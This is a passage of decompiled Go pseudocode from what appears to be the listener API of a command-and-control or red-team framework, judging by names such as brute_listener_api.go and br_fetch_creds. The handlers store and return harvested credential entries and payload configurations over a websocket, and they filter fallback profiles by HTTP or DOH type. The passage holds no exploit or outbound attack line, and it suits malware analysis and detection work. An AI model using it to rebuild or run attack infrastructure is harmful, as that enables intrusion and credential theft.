  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  void *v11; // rdx
  __int64 v12; // rsi
  __int64 v13; // rbx
  __int64 v14; // rax
  __int64 v15; // rcx
  void **v16; // r11
  __int64 v17; // rcx
  void **v18; // r11
  _QWORD *v19; // rax
  void *v20; // rdx
  _QWORD *v21; // rax
  void *v22; // rcx
  _QWORD *v23; // rax
  __int64 v24; // rcx
  void **v25; // r11
  __int64 v26; // rbx
  RTYPE *v28; // rdx
  __int64 v29; // rdi
  __int64 v30; // rdx
  __int64 v31; // rax
  __int64 v32; // rax
  __int64 v33; // rbx
  __int64 v34; // rbx
  unsigned __int64 v35; // rax
  __int64 v36; // r8
  __int64 v37; // r9
  unsigned __int64 v38; // rdi
  __int64 v39; // r10
  __int64 v40; // rdx
  __int64 v41; // rsi
  __int64 v42; // rax
  __int64 v43; // rcx
  __int64 v44; // rbx
  __int64 v45; // rcx
  void **v46; // r11
  __int64 v47; // rbx
  _QWORD *v48; // rax
  void *v49; // rdx
  _QWORD *v50; // rax
  void *v51; // rcx
  _QWORD *v52; // rax
  __int64 v53; // rcx
  void **v54; // r11
  RTYPE *v55; // [rsp+0h] [rbp-78h]
  __int64 v56; // [rsp+8h] [rbp-70h]
  unsigned __int64 v57; // [rsp+10h] [rbp-68h]
  unsigned __int64 v58; // [rsp+18h] [rbp-60h]
  int v59; // [rsp+20h] [rbp-58h]
  __int64 v60; // [rsp+20h] [rbp-58h]
  __int64 v61; // [rsp+28h] [rbp-50h]
  __int64 v62; // [rsp+28h] [rbp-50h]
  __int64 v63; // [rsp+28h] [rbp-50h]
  __int64 v64; // [rsp+30h] [rbp-48h]
  __int64 v65; // [rsp+38h] [rbp-40h]
  __int64 v66; // [rsp+38h] [rbp-40h]
  __int64 v67; // [rsp+38h] [rbp-40h]
  __int64 v68; // [rsp+40h] [rbp-38h] BYREF
  void *v69; // [rsp+48h] [rbp-30h]
  __int64 v70; // [rsp+50h] [rbp-28h]
  __int64 v71; // [rsp+58h] [rbp-20h]
  __int64 v72; // [rsp+60h] [rbp-18h]
  __int64 v73; // [rsp+68h] [rbp-10h]
  __int64 v74; // [rsp+80h] [rbp+8h]
  __int64 v75; // [rsp+88h] [rbp+10h]
  __int64 v76; // [rsp+90h] [rbp+18h]
  __QWORD__BYTE v77; // 0:kr00_16.16
  __QWORD__BYTE v78; // 0:kr10_16.16

  while ( (unsigned __int64)&v68 <= *(_QWORD *)(v3 + 16) )
  {
    v74 = a1;
    v75 = a2;
    v76 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v74;
    a2 = v75;
    a3 = v76;
  }
  v73 = a2;
  v72 = a3;
  v64 = a1;
  v65 = runtime.makemap_small(a1);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v65, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v65, "status", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C0;
  v71 = runtime.convT64(v64);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v65, "task", 4);
  *v8 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v71;
    *v10 = (void *)v71;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v71;
  }
  v8[1] = v9;
  v77 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v72, "add_creds", 9);
  v11 = *(void **)(v77._0 + 8LL);
  v12 = *(_QWORD *)v77._0;
  if ( v77._1 != 0 )
  {
    v56 = *(_QWORD *)v77._0;
    v69 = *(void **)(v77._0 + 8LL);
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    {
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v11 = v69;
      v12 = v56;
    }
    v13 = qword_B59AD8 + 1;
    v14 = qword_B59AD0;
    if ( qword_B59AE0 < (unsigned __int64)(qword_B59AD8 + 1) )
    {
      v14 = runtime.growslice(1, &`RTYPE_interface {}`);
      qword_B59AE0 = v15;
      if ( dword_B89DB0 != 0 )
      {
        v16 = runtime.gcWriteBarrier2();
        *v16 = (void *)v14;
        v16[1] = (void *)qword_B59AD0;
      }
      qword_B59AD0 = v14;
      v11 = v69;
      v12 = v56;
    }
    qword_B59AD8 = v13;
    v17 = 16 * (v13 - 1);
    *(_QWORD *)(v14 + v17) = v12;
    if ( dword_B89DB0 != 0 )
    {
      v18 = runtime.gcWriteBarrier2();
      *v18 = v11;
      v18[1] = *(void **)(v14 + v17 + 8);
    }
    *(_QWORD *)(v14 + v17 + 8) = v11;
    v66 = runtime.makemap_small(v14);
    v19 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v66, "access", 6);
    *v19 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v20 = (void *)v19[1];
      *runtime.gcWriteBarrier1() = v20;
    }
    v19[1] = &unk_B2D6C8;
    v21 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v66, "status", 6);
    *v21 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v22 = (void *)v21[1];
      *runtime.gcWriteBarrier1() = v22;
    }
    v21[1] = &unk_B2D6C8;
    v71 = runtime.convT64(v64);
    v23 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v66, "task", 4);
    *v23 = &RTYPE_int;
    if ( dword_B89DB0 != 0 )
    {
      v25 = runtime.gcWriteBarrier2();
      v24 = v71;
      *v25 = (void *)v71;
      v25[1] = (void *)v23[1];
    }
    else
    {
      v24 = v71;
    }
    v23[1] = v24;
    v26 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v26 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v26);
    main.write_websocket(v73, v66);
    return runtime.newproc(&off_8956C0);
  }
  else
  {
    v78 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v72, "del_creds", 9);
    v28 = *(RTYPE **)v78._0;
    v29 = *(_QWORD *)(v78._0 + 8LL);
    if ( v78._1 != 0 )
    {
      v68 = *(_QWORD *)(v78._0 + 8LL);
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      {
        v55 = v28;
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v28 = v55;
        v29 = v68;
      }
      if ( v28 != &`RTYPE_map[string]interface {}` )
        runtime.panicdottypeE(v28, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
      v30 = qword_B59AD8;
      v61 = qword_B59AD8;
      v31 = 0;
      while ( v31 < v30 )
      {
        if ( v31 >= (unsigned __int64)qword_B59AD8 )
          runtime.panicIndex(v31, &`RTYPE_map[string]interface {}`, qword_B59AD8);
        v57 = v31;
        v32 = reflect.DeepEqual(
                *(_QWORD *)(qword_B59AD0 + 16 * v31),
                *(_QWORD *)(qword_B59AD0 + 16 * v31 + 8),
                &`RTYPE_map[string]interface {}`,
                v29);
        if ( (_BYTE)v32 != 0 )
        {
          if ( v57 > qword_B59AE0 )
            runtime.panicSliceAcap(v32, v33, v57);
          v34 = qword_B59AD8;
          v35 = v57 + 1;
          if ( qword_B59AD8 < v57 + 1 )
            runtime.panicSliceB(v35, qword_B59AD8);
          v36 = qword_B59AD8 - 1;
          v37 = qword_B59AD0;
          v38 = qword_B59AD8 - v57;
          v39 = qword_B59AE0;
          v40 = qword_B59AD0 + ((16 * v35) & ((__int64)(1 - (qword_B59AE0 - v57)) >> 63));
          v41 = qword_B59AD8 - v57 - 1;
          if ( qword_B59AE0 < (unsigned __int64)(qword_B59AD8 - 1) )
          {
            v62 = qword_B59AD8;
            v59 = qword_B59AD8 - v57 - 1;
            v70 = qword_B59AD0 + ((16 * v35) & ((__int64)(1 - (qword_B59AE0 - v57)) >> 63));
            v58 = qword_B59AD8 - v57;
            v42 = runtime.growslice(v41, &`RTYPE_interface {}`);
            LODWORD(v40) = v70;
            LODWORD(v41) = v59;
            v38 = v58;
            v37 = v42;
            v39 = v43;
            v36 = v44;
            v34 = v62;
          }
          v70 = v37;
          v63 = v39;
          v60 = v36;
          v31 = runtime.typedslicecopy(
                  (unsigned int)&`RTYPE_interface {}`,
                  v37 + ((16 * (v34 - v38)) & ((__int64)(v34 - v38 - v39) >> 63)),
                  (int)v36 - ((int)v34 - (int)v38),
                  v40,
                  v41,
                  v36,
                  v37,
                  v39,
                  16 * ((int)v34 - (int)v38));
          qword_B59AD8 = v60;
          qword_B59AE0 = v63;
          if ( dword_B89DB0 != 0 )
          {
            v46 = runtime.gcWriteBarrier2();
            v45 = v70;
            *v46 = (void *)v70;
            v46[1] = (void *)qword_B59AD0;
          }
          else
          {
            v45 = v70;
          }
          qword_B59AD0 = v45;
          break;
        }
        v31 = v57 + 1;
        v30 = v61;
        v29 = v68;
      }
      v47 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v47 != 0 )
        v31 = `sync.(*Mutex).unlockSlow`(&stru_B898E8, v47);
      v67 = runtime.makemap_small(v31);
      v48 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v67, "access", 6);
      *v48 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v49 = (void *)v48[1];
        *runtime.gcWriteBarrier1() = v49;
      }
      v48[1] = &unk_B2D6C8;
      v50 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v67, "status", 6);
      *v50 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v51 = (void *)v50[1];
        *runtime.gcWriteBarrier1() = v51;
      }
      v50[1] = &unk_B2D6C8;
      v71 = runtime.convT64(v64);
      v52 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v67, "task", 4);
      *v52 = &RTYPE_int;
      if ( dword_B89DB0 != 0 )
      {
        v54 = runtime.gcWriteBarrier2();
        v53 = v71;
        *v54 = (void *)v71;
        v54[1] = (void *)v52[1];
      }
      else
      {
        v53 = v71;
      }
      v52[1] = v53;
      main.write_websocket(v73, v67);
      return runtime.newproc(&off_8956C0);
    }
    else
    {
      return main.write_websocket(v73, v65);
    }
  }
}


/* ---- main.br_fetch_creds  @ ./brute_listener_api.go:3336  ---- */
// main.br_fetch_creds
__int64 __golang main.br_fetch_creds(__int64 a1, __int64 a2)
{
  __int64 v2; // r14
  __int64 v3; // rax
  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  _QWORD *v11; // rax
  __int64 v12; // rcx
  void **v13; // r11
  __int64 v14; // rbx
  __int64 v16; // [rsp+0h] [rbp-28h]
  __int64 v17; // [rsp+8h] [rbp-20h]
  __int64 v18; // [rsp+10h] [rbp-18h]
  __int64 v19; // [rsp+10h] [rbp-18h]
  __int64 v20; // [rsp+18h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+28h] [rbp+0h] BYREF
  __int64 v22; // [rsp+30h] [rbp+8h]
  __int64 v23; // [rsp+38h] [rbp+10h]

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v2 + 16) )
  {
    v22 = a1;
    v23 = a2;
    runtime.morestack_noctxt(a1);
    a1 = v22;
    a2 = v23;
  }
  v20 = a2;
  v16 = a1;
  v3 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1);
  if ( (_DWORD)v3 != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v17 = runtime.makemap_small(v3);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v17, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v17, "status", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v18 = runtime.convT64(v16);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v17, "task", 4);
  *v8 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v18;
    *v10 = (void *)v18;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v18;
  }
  v8[1] = v9;
  v19 = runtime.convTslice(qword_B59AD0, qword_B59AD8, qword_B59AE0);
  v11 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v17, "credentials", 11);
  *v11 = &`RTYPE_[]interface {}`;
  if ( dword_B89DB0 != 0 )
  {
    v13 = runtime.gcWriteBarrier2();
    v12 = v19;
    *v13 = (void *)v19;
    v13[1] = (void *)v11[1];
  }
  else
  {
    v12 = v19;
  }
  v11[1] = v12;
  v14 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v14 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v14);
  return main.write_websocket(v20, v17);
}


/* ---- main.br_set_payload_config  @ ./brute_listener_api.go:3348  ---- */
// main.br_set_payload_config
__int64 __golang main.br_set_payload_config(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  __int64 v11; // rdx
  _QWORD *v12; // rax
  void *v13; // rcx
  void **v14; // r11
  _QWORD *v16; // rax
  void *v17; // rcx
  void **v18; // r11
  _QWORD *v19; // rax
  void *v20; // rdx
  _QWORD *v21; // rax
  __int64 v22; // rsi
  void **v23; // r11
  __int64 v24; // rbx
  __int64 v25; // [rsp+30h] [rbp-C0h]
  __int64 v26; // [rsp+38h] [rbp-B8h]
  __int64 v27; // [rsp+40h] [rbp-B0h]
  void *v28; // [rsp+48h] [rbp-A8h]
  __int64 v29; // [rsp+50h] [rbp-A0h]
  void *v30; // [rsp+58h] [rbp-98h]
  __int64 v31; // [rsp+60h] [rbp-90h]
  __int64 v32; // [rsp+68h] [rbp-88h]
  __int64 v33; // [rsp+70h] [rbp-80h]
  __int64 v34; // [rsp+78h] [rbp-78h]
  __int64 v35; // [rsp+80h] [rbp-70h]
  _QWORD v36[13]; // [rsp+88h] [rbp-68h] BYREF
  __int64 v37; // [rsp+F8h] [rbp+8h]
  __int64 v38; // [rsp+100h] [rbp+10h]
  __int64 v39; // [rsp+108h] [rbp+18h]
  __QWORD__BYTE v40; // 0:kr00_16.16
  __QWORD__BYTE v41; // 0:kr10_16.16

  while ( (unsigned __int64)&v36[1] <= *(_QWORD *)(v3 + 16) )
  {
    v37 = a1;
    v38 = a2;
    v39 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v37;
    a2 = v38;
    a3 = v39;
  }
  v35 = a2;
  v34 = a3;
  v27 = a1;
  v29 = runtime.makemap_small(a1);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v29, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v29, "status", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C0;
  v33 = runtime.convT64(v27);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v29, "task", 4);
  *v8 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v33;
    *v10 = (void *)v33;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v33;
  }
  v8[1] = v9;
  v40 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v34, "payload_config", 14);
  if ( v40._1 != 0 )
  {
    v11 = *(RTYPE **)v40._0 == &`RTYPE_map[string]interface {}` ? *(_QWORD *)(v40._0 + 8LL) : 0LL;
    if ( *(RTYPE **)v40._0 == &`RTYPE_map[string]interface {}` )
    {
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      {
        v31 = v11;
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v11 = v31;
      }
      memset(v36, 0, 96);
      runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v11, v36);
      while ( v36[0] != 0 )
      {
        v25 = *(_QWORD *)v36[1];
        v28 = *(void **)(v36[1] + 8LL);
        v16 = (_QWORD *)runtime.mapassign_faststr(
                          &`RTYPE_map[string]interface {}`,
                          qword_B59108,
                          *(_QWORD *)v36[0],
                          *(_QWORD *)(v36[0] + 8LL));
        *v16 = v25;
        if ( dword_B89DB0 != 0 )
        {
          v18 = runtime.gcWriteBarrier2();
          v17 = v28;
          *v18 = v28;
          v18[1] = (void *)v16[1];
        }
        else
        {
          v17 = v28;
        }
        v16[1] = v17;
        runtime.mapiternext(v36);
      }
      v19 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v29, "status", 6);
      *v19 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v20 = (void *)v19[1];
        *runtime.gcWriteBarrier1() = v20;
      }
      v19[1] = &unk_B2D6C8;
      v32 = qword_B59108;
      v21 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v29, "payload_config", 14);
      *v21 = &`RTYPE_map[string]interface {}`;
      if ( dword_B89DB0 != 0 )
      {
        v23 = runtime.gcWriteBarrier2();
        v22 = v32;
        *v23 = (void *)v32;
        v23[1] = (void *)v21[1];
      }
      else
      {
        v22 = v32;
      }
      v21[1] = v22;
      v24 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v24 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v24);
    }
  }
  v41 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v34, "show", 4);
  if ( v41._1 != 0 )
  {
    v26 = *(_QWORD *)v41._0;
    v30 = *(void **)(v41._0 + 8LL);
    v12 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v29, "show", 4);
    *v12 = v26;
    if ( dword_B89DB0 != 0 )
    {
      v14 = runtime.gcWriteBarrier2();
      v13 = v30;
      *v14 = v30;
      v14[1] = (void *)v12[1];
    }
    else
    {
      v13 = v30;
    }
    v12[1] = v13;
  }
  return main.write_websocket(v35, v29);
}


/* ---- main.br_get_fallback_profiles  @ ./brute_listener_api.go:3372  ---- */
// main.br_get_fallback_profiles
__int64 __golang main.br_get_fallback_profiles(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  _QWORD *v11; // rax
  __int64 v12; // rdx
  void **v13; // r11
  unsigned __int64 v14; // rax
  __int64 v15; // rcx
  __int64 i; // rdx
  __int64 *v17; // rdx
  __int64 v18; // r8
  __int64 v19; // rdx
  unsigned __int64 v20; // rcx
  __int64 v21; // rax
  __int64 v22; // rbx
  __int64 v23; // rdx
  void *v24; // rsi
  void **v25; // r11
  __int64 v26; // rbx
  _QWORD *v27; // rax
  __int64 v28; // rcx
  void **v29; // r11
  __int64 v31; // [rsp+50h] [rbp-B8h]
  __int64 v32; // [rsp+50h] [rbp-B8h]
  unsigned __int64 v33; // [rsp+58h] [rbp-B0h]
  unsigned __int64 v34; // [rsp+58h] [rbp-B0h]
  __int64 v35; // [rsp+60h] [rbp-A8h]
  __int64 v36; // [rsp+68h] [rbp-A0h]
  __int64 v37; // [rsp+70h] [rbp-98h]
  __int64 v38; // [rsp+78h] [rbp-90h]
  __int64 v39; // [rsp+78h] [rbp-90h]
  void *v40; // [rsp+80h] [rbp-88h]
  __int64 v41; // [rsp+88h] [rbp-80h]
  __int64 v42; // [rsp+88h] [rbp-80h]
  __int64 v43; // [rsp+88h] [rbp-80h]
  __int64 v44; // [rsp+90h] [rbp-78h] BYREF
  __int64 v45; // [rsp+98h] [rbp-70h]
  _QWORD v46[13]; // [rsp+A0h] [rbp-68h] BYREF
  __int64 v47; // [rsp+110h] [rbp+8h]
  __int64 v48; // [rsp+118h] [rbp+10h]
  __int64 v49; // [rsp+120h] [rbp+18h]
  __QWORD__BYTE v50; // 0:kr00_16.16
  __QWORD__BYTE v51; // 0:kr10_16.16

  while ( (unsigned __int64)&v44 <= *(_QWORD *)(v3 + 16) )
  {
    v47 = a1;
    v48 = a2;
    v49 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v47;
    a2 = v48;
    a3 = v49;
  }
  v45 = a2;
  v44 = a3;
  v36 = a1;
  v37 = runtime.makemap_small(a1);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v37, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v37, "status", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v41 = runtime.convT64(v36);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v37, "task", 4);
  *v8 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v41;
    *v10 = (void *)v41;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v41;
  }
  v8[1] = v9;
  v50 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v44, "type", 4);
  if ( v50._1 != 0 )
  {
    if ( *(RTYPE **)v50._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v50._0, &RTYPE_string, &`RTYPE_interface {}`);
    v42 = runtime.convTstring(**(_QWORD **)(v50._0 + 8LL), *(_QWORD *)(*(_QWORD *)(v50._0 + 8LL) + 8LL));
    v11 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v37, "type", 4);
    *v11 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v13 = runtime.gcWriteBarrier2();
      v12 = v42;
      *v13 = (void *)v42;
      v13[1] = (void *)v11[1];
    }
    else
    {
      v12 = v42;
    }
    v11[1] = v12;
  }
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  memset(v46, 0, 96);
  runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B59108, v46);
  v14 = 0;
  v15 = 0;
  for ( i = 0; ; i = v31 )
  {
    v32 = i;
    v34 = v14;
    v39 = v15;
    if ( v46[0] == 0 )
      break;
    if ( *(RTYPE **)v46[1] != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(*(_QWORD *)v46[1], &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    v35 = *(_QWORD *)(v46[0] + 8LL);
    v40 = *(void **)v46[0];
    v51 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, *(_QWORD *)(v46[1] + 8LL), "type", 4);
    if ( v51._1 != 0 )
    {
      if ( *(RTYPE **)v51._0 != &RTYPE_string )
        runtime.panicdottypeE(*(_QWORD *)v51._0, &RTYPE_string, &`RTYPE_interface {}`);
      v17 = *(__int64 **)(v51._0 + 8LL);
      v18 = v17[1];
      v19 = *v17;
      if ( v18 != 4 || *(_DWORD *)v19 != 1347703880 )
      {
        if ( v18 != 3 )
        {
          v20 = v34;
          v22 = v32;
          v21 = v39;
          goto LABEL_18;
        }
        if ( *(_WORD *)v19 != 20292 )
        {
          v20 = v34;
          v22 = v32;
          v21 = v39;
          goto LABEL_18;
        }
        if ( *(_BYTE *)(v19 + 2) != 72 )
        {
          v20 = v34;
          v22 = v32;
          v21 = v39;
          goto LABEL_18;
        }
      }
      v20 = v34;
      if ( v34 < v32 + 1 )
      {
        v21 = runtime.growslice(1, &RTYPE_string);
      }
      else
      {
        v21 = v39;
        v22 = v32 + 1;
      }
      v23 = 16 * (v22 - 1);
      *(_QWORD *)(v21 + v23 + 8) = v35;
      if ( dword_B89DB0 != 0 )
      {
        v25 = runtime.gcWriteBarrier2();
        v24 = v40;
        *v25 = v40;
        v25[1] = *(void **)(v21 + v23);
      }
      else
      {
        v24 = v40;
      }
      *(_QWORD *)(v21 + v23) = v24;
    }
    else
    {
      v20 = v34;
      v22 = v32;
      v21 = v39;
    }
LABEL_18:
    v33 = v20;
    v31 = v22;
    v38 = v21;
    runtime.mapiternext(v46);
    v14 = v33;
    v15 = v38;
  }
  v26 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v26 != 0 )
  {
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v26);
    v14 = v34;
    v15 = v39;
    i = v32;
  }
  v43 = runtime.convTslice(v15, i, v14);
  v27 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v37, "profile_list", 12);
  *v27 = &`RTYPE_[]string`;
  if ( dword_B89DB0 != 0 )
  {
    v29 = runtime.gcWriteBarrier2();
    v28 = v43;
    *v29 = (void *)v43;
    v29[1] = (void *)v27[1];
  }
  else
  {
    v28 = v43;
  }
  v27[1] = v28;
  return main.write_websocket(v45, v37);
}


/* ---- main.br_fetch_payload_config  @ ./brute_listener_api.go:3395  ---- */
// main.br_fetch_payload_config
__int64 __golang main.br_fetch_payload_config(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  _QWORD *v11; // rax
  void *v12; // rsi
  _QWORD *v13; // rax
  void *v14; // rdx
  void **v15; // r11
  _QWORD *v16; // rax
  void *v17; // rdx
  __int64 v18; // rax
  __int64 *v19; // rdx
  __int64 *v20; // rax
  _QWORD *v21; // rax
  void *v22; // rdx
  void **v23; // r11
  unsigned __int64 v24; // rax
  __int64 v25; // rcx
  __int64 i; // rdx
  __int64 v27; // rbx
  __int64 v29; // rcx
  __int64 v30; // rdi
  _QWORD *v31; // rax
  void *v32; // rcx
  void **v33; // r11
  _QWORD *v34; // rax
  __int64 v35; // rcx
  void **v36; // r11
  __int64 *v37; // rdx
  __int64 v38; // r8
  __int64 v39; // rdx
  unsigned __int64 v40; // rcx
  __int64 v41; // rax
  __int64 v42; // rbx
  __int64 v43; // rdx
  void *v44; // rsi
  void **v45; // r11
  _QWORD *v46; // rax
  __int64 v47; // rcx
  void **v48; // r11
  __int64 v49; // [rsp+50h] [rbp-F8h]
  __int64 v50; // [rsp+58h] [rbp-F0h]
  __int64 v51; // [rsp+58h] [rbp-F0h]
  unsigned __int64 v52; // [rsp+60h] [rbp-E8h]
  unsigned __int64 v53; // [rsp+60h] [rbp-E8h]
  __int64 v54; // [rsp+68h] [rbp-E0h]
  __int64 v55; // [rsp+70h] [rbp-D8h]
  __int64 v56; // [rsp+78h] [rbp-D0h]
  __int64 v57; // [rsp+80h] [rbp-C8h]
  __int64 v58; // [rsp+80h] [rbp-C8h]
  __int64 v59; // [rsp+88h] [rbp-C0h]
  void *v60; // [rsp+90h] [rbp-B8h] BYREF
  __int64 v61; // [rsp+98h] [rbp-B0h]
  __int64 v62; // [rsp+A0h] [rbp-A8h]
  void *v63; // [rsp+A8h] [rbp-A0h]
  void *v64; // [rsp+B0h] [rbp-98h]
  void *v65; // [rsp+B8h] [rbp-90h]
  __int64 v66; // [rsp+C0h] [rbp-88h]
  __int64 v67; // [rsp+C8h] [rbp-80h]
  __int64 v68; // [rsp+D0h] [rbp-78h]
  __int64 v69; // [rsp+D8h] [rbp-70h]
  _QWORD v70[13]; // [rsp+E0h] [rbp-68h] BYREF
  __int64 v71; // [rsp+150h] [rbp+8h]
  __int64 v72; // [rsp+158h] [rbp+10h]
  __int64 v73; // [rsp+160h] [rbp+18h]
  __QWORD__BYTE v74; // 0:kr00_16.16
  __QWORD__BYTE v75; // 0:kr10_16.16
  __QWORD__BYTE v76; // 0:kr20_16.16

  while ( (unsigned __int64)&v60 <= *(_QWORD *)(v3 + 16) )
